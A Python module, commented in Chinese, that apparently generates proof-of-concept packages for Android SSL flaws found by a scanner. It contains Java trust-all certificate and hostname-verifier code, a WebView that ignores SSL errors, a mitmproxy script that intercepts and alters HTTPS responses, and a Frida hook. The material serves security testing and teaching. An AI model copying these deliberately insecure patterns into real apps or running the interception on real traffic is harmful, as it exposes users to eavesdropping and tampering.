#!/usr/bin/env python3

"""
高级PoC生成器
============

基于QARK项目理念，为检测到的安全漏洞自动生成概念验证(PoC)代码。
支持多种攻击场景和测试用例的自动化生成，帮助开发者理解漏洞的实际影响。
"""

import json
import logging
import os
import re
import tempfile
from abc import ABC, abstractmethod
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple, Union


logger = logging.getLogger(__name__)


@dataclass
class PoCMetadata:
    """PoC元数据"""

    poc_id: str
    title: str
    description: str
    severity: str
    attack_type: str
    prerequisites: List[str]
    environment: Dict[str, str]
    expected_outcome: str
    mitigation_tested: bool


@dataclass
class PoCCode:
    """PoC代码结构"""

    language: str
    framework: str
    code: str
    dependencies: List[str]
    execution_steps: List[str]
    verification_points: List[str]


@dataclass
class GeneratedPoC:
    """生成的PoC完整结构"""

    metadata: PoCMetadata
    code_samples: List[PoCCode]
    test_scenarios: List[Dict[str, Any]]
    documentation: str
    automation_scripts: Dict[str, str]  # 自动化测试脚本


class PoCGeneratorInterface(ABC):
    """PoC生成器接口"""

    @abstractmethod
    def generate_poc(self, rule_id: str, finding_details: Dict[str, Any]) -> Optional[GeneratedPoC]:
        """生成PoC"""
        pass

    @abstractmethod
    def get_supported_rules(self) -> List[str]:
        """获取支持的规则列表"""
        pass


class SSLPoCGenerator(PoCGeneratorInterface):
    """SSL相关漏洞PoC生成器"""

    def get_supported_rules(self) -> List[str]:
        return ["android_insecure_ssl", "android_webview_ignore_ssl"]

    def generate_poc(self, rule_id: str, finding_details: Dict[str, Any]) -> Optional[GeneratedPoC]:
        """生成SSL漏洞PoC"""
        if rule_id == "android_insecure_ssl":
            return self._generate_ssl_bypass_poc(finding_details)
        if rule_id == "android_webview_ignore_ssl":
            return self._generate_webview_ssl_poc(finding_details)
        return None

    def _generate_ssl_bypass_poc(self, finding_details: Dict[str, Any]) -> GeneratedPoC:
        """生成SSL绕过PoC"""
        metadata = PoCMetadata(
            poc_id="ssl_bypass_mitm",
            title="SSL证书验证绕过攻击演示",
            description="演示如何利用不安全的SSL实现进行中间人攻击",
            severity="high",
            attack_type="Man-in-the-Middle Attack",
            prerequisites=[
                "目标应用安装在测试设备上",
                "网络代理工具 (Burp Suite, OWASP ZAP等)",
                "自签名证书生成能力",
                "网络访问控制权限",
            ],
            environment={
                "target_device": "Android 8.0+",
                "proxy_tool": "Burp Suite Professional",
                "network": "Controlled test environment",
                "certificates": "Self-signed CA",
            },
            expected_outcome="成功拦截和修改HTTPS通信，证明SSL验证缺陷",
            mitigation_tested=True,
        )

        # Java PoC代码
        java_poc = PoCCode(
            language="java",
            framework="Android SDK",
            code="""
/**
 * SSL绕过攻击PoC - 演示如何利用不安全的SSL实现
 * 仅用于安全测试和教育目的
 */
public class SSLBypassPoCDemonstration {

    /**
     * 演示：创建信任所有证书的不安全客户端
     * 警告：此代码展示了安全漏洞，不应在生产环境使用
     */
    public static class UnsafeSSLClient {

        // 不安全的TrustManager - 接受所有证书
        private static final TrustManager[] TRUST_ALL_CERTS = new TrustManager[] {
            new X509TrustManager() {
                @Override
                public X509Certificate[] getAcceptedIssuers() {
                    return new X509Certificate[0];
                }

                @Override
                public void checkClientTrusted(X509Certificate[] certs, String authType) {
                    // 故意留空 - 安全漏洞演示
                }

                @Override
                public void checkServerTrusted(X509Certificate[] certs, String authType) {
                    // 故意留空 - 安全漏洞演示
                }
            }
        };

        // 不安全的HostnameVerifier - 接受所有主机名
        private static final HostnameVerifier ALLOW_ALL_HOSTNAMES = new HostnameVerifier() {
            @Override
            public boolean verify(String hostname, SSLSession session) {
                return true; // 危险：接受所有主机名
            }
        };

        /**
         * 创建不安全的HTTPS连接 - 演示漏洞利用
         */
        public static void demonstrateUnsafeConnection(String targetUrl) {
            try {
                // 创建信任所有证书的SSL上下文
                SSLContext sslContext = SSLContext.getInstance("TLS");
                sslContext.init(null, TRUST_ALL_CERTS, new SecureRandom());

                URL url = new URL(targetUrl);
                HttpsURLConnection connection = (HttpsURLConnection) url.openConnection();

                // 应用不安全的SSL配置
                connection.setSSLSocketFactory(sslContext.getSocketFactory());
                connection.setHostnameVerifier(ALLOW_ALL_HOSTNAMES);

                // 建立连接 - 此时会接受任何证书，包括恶意证书
                connection.connect();

                System.out.println("警告：成功建立了不安全的HTTPS连接！");
                System.out.println("证书验证被绕过，可能遭受MITM攻击");

                // 读取响应以演示数据可能被篡改
                BufferedReader reader = new BufferedReader(
                    new InputStreamReader(connection.getInputStream())
                );
                String response = reader.lines().collect(Collectors.joining("\\n"));
                System.out.println("接收到的数据（可能已被篡改）: " + response);

            } catch (Exception e) {
                System.err.println("连接失败: " + e.getMessage());
            }
        }
    }

    /**
     * 对比：安全的SSL实现
     */
    public static class SecureSSLClient {

        public static void demonstrateSecureConnection(String targetUrl) {
            try {
                URL url = new URL(targetUrl);
                HttpsURLConnection connection = (HttpsURLConnection) url.openConnection();

                // 使用系统默认的安全SSL配置
                // 不设置自定义SSLSocketFactory和HostnameVerifier

                connection.connect(); // 会进行严格的证书验证

                System.out.println("成功建立安全的HTTPS连接");

            } catch (SSLException e) {
                System.out.println("SSL验证失败 - 这是正确的安全行为");
                System.out.println("错误: " + e.getMessage());
            } catch (Exception e) {
                System.err.println("连接错误: " + e.getMessage());
            }
        }
    }

    /**
     * PoC主程序 - 演示安全和不安全实现的对比
     */
    public static void main(String[] args) {
        String testUrl = "https://self-signed.badssl.com/"; // 自签名证书测试站点

        System.out.println("=== SSL绕过PoC演示 ===");
        System.out.println("测试URL: " + testUrl);
        System.out.println();

        System.out.println("1. 不安全实现测试（漏洞演示）:");
        UnsafeSSLClient.demonstrateUnsafeConnection(testUrl);
        System.out.println();

        System.out.println("2. 安全实现测试（正确行为）:");
        SecureSSLClient.demonstrateSecureConnection(testUrl);
        System.out.println();

        System.out.println("=== 分析结果 ===");
        System.out.println("不安全实现: 接受了无效证书，存在MITM风险");
        System.out.println("安全实现: 正确拒绝了无效证书，保护了通信安全");
    }
}
            """,
            dependencies=[
                "java.net.URL",
                "javax.net.ssl.*",
                "java.security.SecureRandom",
                "java.io.BufferedReader",
            ],
            execution_steps=[
                "编译Java代码到Android项目中",
                "配置网络权限",
                "运行UnsafeSSLClient演示",
                "使用代理工具拦截流量",
                "观察SSL验证绕过效果",
                "对比SecureSSLClient的安全行为",
            ],
            verification_points=[
                "验证不安全客户端接受自签名证书",
                "确认代理工具可以拦截和修改HTTPS流量",
                "验证安全客户端正确拒绝无效证书",
                "检查网络流量中的证书验证行为",
            ],
        )

        # Python自动化测试脚本
        python_automation = PoCCode(
            language="python",
            framework="mitmproxy",
            code='''
#!/usr/bin/env python3
"""
SSL绕过自动化测试脚本
使用mitmproxy进行自动化MITM攻击测试
"""

import ssl
import socket
import threading
import time
from mitmproxy import http, ctx
from mitmproxy.tools.dump import DumpMaster
from mitmproxy.options import Options

class SSLBypassTester:
    def __init__(self):
        self.intercepted_requests = []
        self.modified_responses = []

    def request(self, flow: http.HTTPFlow) -> None:
        """拦截并记录HTTPS请求"""
        if flow.request.scheme == "https":
            self.intercepted_requests.append({
                "url": flow.request.pretty_url,
                "method": flow.request.method,
                "headers": dict(flow.request.headers),
                "timestamp": time.time()
            })

            # 记录证书验证绕过
            ctx.log.info(f"成功拦截HTTPS请求: {flow.request.pretty_url}")
            ctx.log.warn("SSL证书验证被绕过！存在安全风险！")

    def response(self, flow: http.HTTPFlow) -> None:
        """修改响应以演示MITM攻击"""
        if flow.request.scheme == "https":
            # 在响应中注入标记，证明内容可被修改
            if "text/html" in flow.response.headers.get("content-type", ""):
                original_content = flow.response.text
                modified_content = original_content + "\\n<!-- MITM攻击成功：内容已被修改 -->"
                flow.response.text = modified_content

                self.modified_responses.append({
                    "url": flow.request.pretty_url,
                    "original_size": len(original_content),
                    "modified_size": len(modified_content),
                    "timestamp": time.time()
                })

                ctx.log.error(f"响应内容已被修改: {flow.request.pretty_url}")

def run_mitm_test():
    """运行MITM测试"""
    print("启动SSL绕过自动化测试...")

    # 配置mitmproxy
    opts = Options(
        listen_host="0.0.0.0",
        listen_port=8080,
        confdir="~/.mitmproxy"
    )

    # 创建测试实例
    tester = SSLBypassTester()

    # 启动代理
    master = DumpMaster(opts)
    master.addons.add(tester)

    try:
        print("代理服务器已启动在 http://localhost:8080")
        print("请配置测试设备使用此代理")
        print("按Ctrl+C停止测试")

        master.run()

    except KeyboardInterrupt:
        print("\\n测试结束")

        # 输出测试结果
        print(f"\\n=== 测试结果 ===")
        print(f"拦截的HTTPS请求数量: {len(tester.intercepted_requests)}")
        print(f"修改的响应数量: {len(tester.modified_responses)}")

        if tester.intercepted_requests:
            print("\\n成功拦截的请求:")
            for req in tester.intercepted_requests[:5]:  # 显示前5个
                print(f"  - {req['method']} {req['url']}")

        if tester.modified_responses:
            print("\\n成功修改的响应:")
            for resp in tester.modified_responses[:5]:
                print(f"  - {resp['url']} (大小: {resp['original_size']} -> {resp['modified_size']})")

        print("\\n⚠️  警告：如果看到拦截的HTTPS流量，说明目标应用存在SSL验证绕过漏洞！")

if __name__ == "__main__":
    run_mitm_test()
            ''',
            dependencies=["mitmproxy", "ssl", "socket", "threading"],
            execution_steps=[
                "安装mitmproxy: pip install mitmproxy",
                "运行脚本启动代理服务器",
                "配置Android设备使用代理",
                "安装mitmproxy证书到设备",
                "运行目标应用触发网络请求",
                "观察拦截结果和修改效果",
            ],
            verification_points=[
                "验证代理成功拦截HTTPS流量",
                "确认响应内容被成功修改",
                "检查SSL证书验证是否被绕过",
                "分析拦截请求的数量和类型",
            ],
        )

        # 测试场景
        test_scenarios = [
            {
                "name": "基础SSL绕过测试",
                "description": "测试应用是否接受自签名证书",
                "setup": [
                    "生成自签名证书",
                    "配置代理服务器使用自签名证书",
                    "配置设备通过代理访问网络",
                ],
                "execution": ["启动目标应用", "触发网络请求", "观察是否出现SSL错误"],
                "expected_result": "安全的应用应该拒绝连接并显示SSL错误",
                "vulnerability_indicator": "应用成功建立连接表明存在SSL验证绕过漏洞",
            },
            {
                "name": "证书固定绕过测试",
                "description": "测试应用的证书固定实现",
                "setup": ["分析应用的证书固定配置", "准备替代证书", "配置证书替换环境"],
                "execution": ["替换原有证书", "测试应用连接", "分析证书验证行为"],
                "expected_result": "正确实现证书固定的应用应该拒绝替代证书",
                "vulnerability_indicator": "接受替代证书表明证书固定实现不当",
            },
        ]

        # 自动化脚本
        automation_scripts = {
            "burp_setup": """
# Burp Suite自动化配置脚本
import json

burp_config = {
    "proxy": {
        "intercept_requests": True,
        "intercept_responses": True,
        "ssl_pass_through": []
    },
    "ssl": {
        "generate_ca_signed_certificates": True,
        "hostname_resolution": "use_alt_names"
    }
}

with open("burp_ssl_test_config.json", "w", encoding="utf-8") as f:
    json.dump(burp_config, f, indent=2)

print("Burp Suite配置已生成: burp_ssl_test_config.json")
            """,
            "frida_hook": """
// Frida脚本：监控SSL验证过程
Java.perform(function() {
    console.log("开始监控SSL验证过程...");

    // Hook SSL验证相关方法
    var TrustManagerImpl = Java.use("com.android.org.conscrypt.TrustManagerImpl");
    TrustManagerImpl.verifyChain.implementation = function(untrustedChain, trustAnchorChain, host, clientAuth, ocspData, tlsSctData) {
        console.log("SSL证书验证被调用");
        console.log("Host: " + host);
        console.log("证书链长度: " + untrustedChain.length);

        try {
            var result = this.verifyChain(untrustedChain, trustAnchorChain, host, clientAuth, ocspData, tlsSctData);
            console.log("证书验证通过");
            return result;
        } catch (e) {
            console.log("证书验证失败: " + e);
            console.log("⚠️ 应用可能会绕过此错误！");
            throw e;
        }
    };

    // Hook可能的绕过方法
    var HttpsURLConnection = Java.use("javax.net.ssl.HttpsURLConnection");
    HttpsURLConnection.setDefaultHostnameVerifier.implementation = function(hostnameVerifier) {
        console.log("⚠️ 检测到自定义HostnameVerifier设置！");
        console.log("这可能是SSL验证绕过的迹象");
        return this.setDefaultHostnameVerifier(hostnameVerifier);
    };
});
            """,
        }

        documentation = """
# SSL绕过漏洞PoC文档

## 概述
此PoC演示了Android应用中不安全SSL实现的安全风险，包括中间人攻击的可能性和数据泄露风险。

## 攻击场景
1. **中间人攻击**: 攻击者在用户和服务器之间插入恶意代理
2. **证书替换**: 使用虚假证书欺骗应用
3. **流量拦截**: 窃取用户敏感数据
4. **内容注入**: 修改服务器响应内容

## 测试环境要求
- Android测试设备 (推荐Android 8.0+)
- 网络代理工具 (Burp Suite, mitmproxy等)
- 受控测试网络环境
- 自签名证书生成能力

## 执行步骤
1. 设置测试环境
2. 配置网络代理
3. 生成测试证书
4. 运行PoC代码
5. 分析测试结果

## 预期结果
- 不安全的应用会接受无效证书
- 代理工具可以成功拦截HTTPS流量
- 响应内容可以被修改
- 敏感数据可能被窃取

## 修复验证
运行安全版本的代码，验证：
- SSL错误被正确处理
- 无效证书被拒绝
- 连接失败并显示错误信息

## 注意事项
- 仅在授权的测试环境中使用
- 不要在生产环境或他人设备上测试
- 遵守相关法律法规和道德准则
        """

        return GeneratedPoC(
            metadata=metadata,
            code_samples=[java_poc, python_automation],
            test_scenarios=test_scenarios,
            documentation=documentation,
            automation_scripts=automation_scripts,
        )

    def _generate_webview_ssl_poc(self, finding_details: Dict[str, Any]) -> GeneratedPoC:
        """生成WebView SSL绕过PoC"""
        metadata = PoCMetadata(
            poc_id="webview_ssl_bypass",
            title="WebView SSL证书忽略攻击演示",
            description="演示WebView忽略SSL错误的安全风险",
            severity="high",
            attack_type="WebView MITM Attack",
            prerequisites=[
                "包含WebView的Android应用",
                "网络代理工具",
                "自签名证书",
                "测试网页服务器",
            ],
            environment={
                "target_component": "WebView",
                "android_version": "Android 7.0+",
                "proxy_tool": "Burp Suite",
                "test_server": "Local HTTPS server with self-signed cert",
            },
            expected_outcome="WebView加载恶意修改的网页内容",
            mitigation_tested=True,
        )

        # Android PoC代码
        android_poc = PoCCode(
            language="java",
            framework="Android WebView",
            code="""
/**
 * WebView SSL绕过漏洞PoC
 * 演示不安全的WebView SSL错误处理
 */
public class WebViewSSLBypassDemo extends AppCompatActivity {

    private WebView webView;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_webview_demo);

        webView = findViewById(R.id.webview);
        setupVulnerableWebView();
    }

    /**
     * 不安全的WebView配置 - 演示漏洞
     */
    private void setupVulnerableWebView() {
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);

        // 危险的WebViewClient - 忽略所有SSL错误
        webView.setWebViewClient(new WebViewClient() {

            @Override
            public void onReceivedSslError(WebView view, SslErrorHandler handler, SslError error) {
                Log.w("SSL", "忽略SSL错误: " + error.toString());

                // 危险：自动继续，忽略SSL错误
                handler.proceed();

                // 显示警告信息用于演示
                showSSLBypassWarning(error);
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                super.onPageFinished(view, url);

                // 注入JavaScript来检测内容是否被修改
                String jsCode =
                    "javascript:(function(){" +
                    "var warning = document.createElement('div');" +
                    "warning.innerHTML = '⚠️ 警告：此内容可能已被MITM攻击修改';" +
                    "warning.style.cssText = 'position:fixed;top:0;left:0;width:100%;background:red;color:white;z-index:9999;padding:10px;text-align:center';" +
                    "document.body.insertBefore(warning, document.body.firstChild);" +
                    "})()";

                view.loadUrl(jsCode);
            }
        });

        // 加载测试页面
        String testUrl = "https://self-signed.badssl.com/";
        webView.loadUrl(testUrl);

        Log.i("WebViewDemo", "加载可能不安全的HTTPS页面: " + testUrl);
    }

    /**
     * 显示SSL绕过警告
     */
    private void showSSLBypassWarning(SslError error) {
        String errorMessage = "SSL错误类型: ";

        if (error.hasError(SslError.SSL_UNTRUSTED)) {
            errorMessage += "不受信任的证书 ";
        }
        if (error.hasError(SslError.SSL_EXPIRED)) {
            errorMessage += "证书已过期 ";
        }
        if (error.hasError(SslError.SSL_IDMISMATCH)) {
            errorMessage += "主机名不匹配 ";
        }
        if (error.hasError(SslError.SSL_NOTYETVALID)) {
            errorMessage += "证书尚未生效 ";
        }

        // 显示警告对话框
        new AlertDialog.Builder(this)
            .setTitle("⚠️ 安全警告")
            .setMessage("检测到SSL验证绕过！\\n\\n" + errorMessage +
                       "\\n\\n这表明应用存在安全漏洞，可能遭受MITM攻击。")
            .setPositiveButton("我了解风险", null)
            .setIcon(android.R.drawable.ic_dialog_alert)
            .show();
    }

    /**
     * 对比：安全的WebView配置
     */
    private void setupSecureWebView() {
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_NEVER_ALLOW);

        // 安全的WebViewClient - 正确处理SSL错误
        webView.setWebViewClient(new WebViewClient() {

            @Override
            public void onReceivedSslError(WebView view, SslErrorHandler handler, SslError error) {
                Log.e("SSL", "SSL错误: " + error.toString());

                // 安全做法：取消连接
                handler.cancel();

                // 显示用户友好的错误页面
                showSecureErrorPage(error);
            }

            @Override
            public void onReceivedError(WebView view, WebResourceRequest request, WebResourceError error) {
                super.onReceivedError(view, request, error);
                Log.e("WebView", "加载错误: " + error.getDescription());
            }
        });
    }

    private void showSecureErrorPage(SslError error) {
        String errorHtml =
            "<html><body style='padding:20px;font-family:Arial'>" +
            "<h2 style='color:red'>🔒 安全连接失败</h2>" +
            "<p>无法建立安全连接到请求的网站。</p>" +
            "<p><strong>错误原因：</strong> SSL证书验证失败</p>" +
            "<p>为了您的安全，连接已被阻止。</p>" +
            "<button onclick='history.back()'>返回</button>" +
            "</body></html>";

        webView.loadDataWithBaseURL(null, errorHtml, "text/html", "UTF-8", null);
    }
}
            """,
            dependencies=["android.webkit.*", "androidx.appcompat.*", "android.app.AlertDialog"],
            execution_steps=[
                "创建Android项目包含WebView",
                "实现不安全的WebViewClient",
                "配置网络代理和自签名证书",
                "运行应用并导航到HTTPS页面",
                "观察SSL错误处理行为",
                "验证内容是否可被修改",
            ],
            verification_points=[
                "WebView是否显示SSL错误页面",
                "onReceivedSslError是否被调用",
                "代理是否成功拦截WebView流量",
                "页面内容是否可被修改",
            ],
        )

        test_scenarios = [
            {
                "name": "WebView SSL错误忽略测试",
                "description": "测试WebView是否忽略SSL证书错误",
                "setup": [
                    "配置本地HTTPS服务器使用自签名证书",
                    "启动代理工具",
                    "配置Android设备使用代理",
                ],
                "execution": [
                    "在WebView中加载自签名证书的HTTPS页面",
                    "观察是否出现SSL错误警告",
                    "检查页面是否正常加载",
                ],
                "expected_result": "安全的WebView应该显示SSL错误并阻止加载",
                "vulnerability_indicator": "页面正常加载表明SSL错误被忽略",
            }
        ]

        return GeneratedPoC(
            metadata=metadata,
            code_samples=[android_poc],
            test_scenarios=test_scenarios,
            documentation="WebView SSL绕过PoC详细文档...",
            automation_scripts={},
        )


class DataLeakagePoCGenerator(PoCGeneratorInterface):
    """数据泄露相关漏洞PoC生成器"""

    def get_supported_rules(self) -> List[str]:
        return ["android_hiddenui", "android_ip_disclosure"]

    def generate_poc(self, rule_id: str, finding_details: Dict[str, Any]) -> Optional[GeneratedPoC]:
        if rule_id == "android_hiddenui":
            return self._generate_hidden_ui_poc(finding_details)
        if rule_id == "android_ip_disclosure":
            return self._generate_ip_disclosure_poc(finding_details)
        return None

    def _generate_hidden_ui_poc(self, finding_details: Dict[str, Any]) -> GeneratedPoC:
        """生成隐藏UI数据泄露PoC"""
        # 实现隐藏UI PoC生成逻辑
        pass

    def _generate_ip_disclosure_poc(self, finding_details: Dict[str, Any]) -> GeneratedPoC:
        """生成IP泄露PoC"""
        # 实现IP泄露PoC生成逻辑
        pass


class EnhancedPoCGenerator:
    """增强的PoC生成器主类"""

    def __init__(self) -> None:
        """初始化PoC生成器"""
        self.logger = logging.getLogger(__name__)
        self.generators: Dict[str, PoCGeneratorInterface] = {}
        self._register_generators()

    def _register_generators(self) -> None:
        """注册PoC生成器"""
        # 注册SSL相关生成器
        ssl_generator = SSLPoCGenerator()
        for rule in ssl_generator.get_supported_rules():
            self.generators[rule] = ssl_generator

        # 注册数据泄露生成器
        data_generator = DataLeakagePoCGenerator()
        for rule in data_generator.get_supported_rules():
            self.generators[rule] = data_generator

        self.logger.debug(f"注册了 {len(self.generators)} 个PoC生成器")

    def generate_poc(self, rule_id: str, finding_details: Dict[str, Any]) -> Optional[GeneratedPoC]:
        """生成指定规则的PoC"""
        generator = self.generators.get(rule_id)
        if not generator:
            self.logger.warning(f"未找到规则 {rule_id} 的PoC生成器")
            return None

        try:
            poc = generator.generate_poc(rule_id, finding_details)
            if poc:
                self.logger.info(f"成功生成规则 {rule_id} 的PoC")
            return poc
        except Exception as e:
            self.logger.error(f"生成PoC失败: {e}")
            return None

    def get_supported_rules(self) -> List[str]:
        """获取支持的规则列表"""
        return list(self.generators.keys())

    def export_poc(self, poc: GeneratedPoC, output_dir: str) -> Dict[str, str]:
        """导出PoC到文件系统"""
        output_path = Path(output_dir)
        output_path.mkdir(parents=True, exist_ok=True)

        exported_files = {}

        try:
            # 导出metadata
            metadata_file = output_path / f"{poc.metadata.poc_id}_metadata.json"
            with open(metadata_file, "w", encoding="utf-8") as f:
                json.dump(asdict(poc.metadata), f, ensure_ascii=False, indent=2)
            exported_files["metadata"] = str(metadata_file)

            # 导出代码样例
            for i, code_sample in enumerate(poc.code_samples):
                ext = {"java": "java", "python": "py", "javascript": "js"}.get(
                    code_sample.language, "txt"
                )
                code_file = output_path / f"{poc.metadata.poc_id}_code_{i}.{ext}"
                with open(code_file, "w", encoding="utf-8") as f:
                    f.write(code_sample.code)
                exported_files[f"code_{i}"] = str(code_file)

            # 导出文档
            doc_file = output_path / f"{poc.metadata.poc_id}_documentation.md"
            with open(doc_file, "w", encoding="utf-8") as f:
                f.write(poc.documentation)
            exported_files["documentation"] = str(doc_file)

            # 导出自动化脚本
            for script_name, script_content in poc.automation_scripts.items():
                script_file = output_path / f"{poc.metadata.poc_id}_{script_name}.py"
                with open(script_file, "w", encoding="utf-8") as f:
                    f.write(script_content)
                exported_files[f"script_{script_name}"] = str(script_file)

            self.logger.info(f"PoC导出完成: {output_dir}")
            return exported_files

        except Exception as e:
            self.logger.error(f"导出PoC失败: {e}")
            return {}

    def generate_comprehensive_poc_suite(
        self, findings: List[Dict[str, Any]], output_dir: str
    ) -> Dict[str, Any]:
        """为多个发现生成综合PoC套件"""
        output_path = Path(output_dir)
        output_path.mkdir(parents=True, exist_ok=True)

        generated_pocs = []
        failed_generations = []

        for finding in findings:
            rule_id = finding.get("rule_id")
            if rule_id:
                poc = self.generate_poc(rule_id, finding)
                if poc:
                    # 导出单个PoC
                    poc_dir = output_path / rule_id
                    exported_files = self.export_poc(poc, str(poc_dir))

                    generated_pocs.append(
                        {
                            "rule_id": rule_id,
                            "poc_id": poc.metadata.poc_id,
                            "files": exported_files,
                            "severity": poc.metadata.severity,
                        }
                    )
                else:
                    failed_generations.append(rule_id)

        # 生成总体报告
        suite_report = {
            "generated_pocs": generated_pocs,
            "failed_generations": failed_generations,
            "total_findings": len(findings),
            "successful_pocs": len(generated_pocs),
            "generation_rate": len(generated_pocs) / len(findings) if findings else 0,
        }

        # 导出套件报告
        report_file = output_path / "poc_suite_report.json"
        with open(report_file, "w", encoding="utf-8") as f:
            json.dump(suite_report, f, ensure_ascii=False, indent=2)

        self.logger.info(f"PoC套件生成完成: {len(generated_pocs)}/{len(findings)} 成功")
        return suite_report


# 使用示例
if __name__ == "__main__":
    # 创建PoC生成器
    poc_generator = EnhancedPoCGenerator()

    # 示例：生成SSL漏洞PoC
    ssl_finding = {
        "rule_id": "android_insecure_ssl",
        "severity": "high",
        "file": "NetworkManager.java",
        "line": 42,
        "description": "Found TrustAllSSLSocketFactory usage",
        "code_snippet": "TrustAllSSLSocketFactory factory = new TrustAllSSLSocketFactory();",
    }

    poc = poc_generator.generate_poc("android_insecure_ssl", ssl_finding)
    if poc:
        print(f"PoC生成成功: {poc.metadata.title}")
        print(f"代码样例数量: {len(poc.code_samples)}")
        print(f"测试场景数量: {len(poc.test_scenarios)}")

        # 导出PoC
        exported = poc_generator.export_poc(poc, "./poc_output")
        print(f"导出文件: {list(exported.keys())}")

    print(f"支持的规则: {poc_generator.get_supported_rules()}")
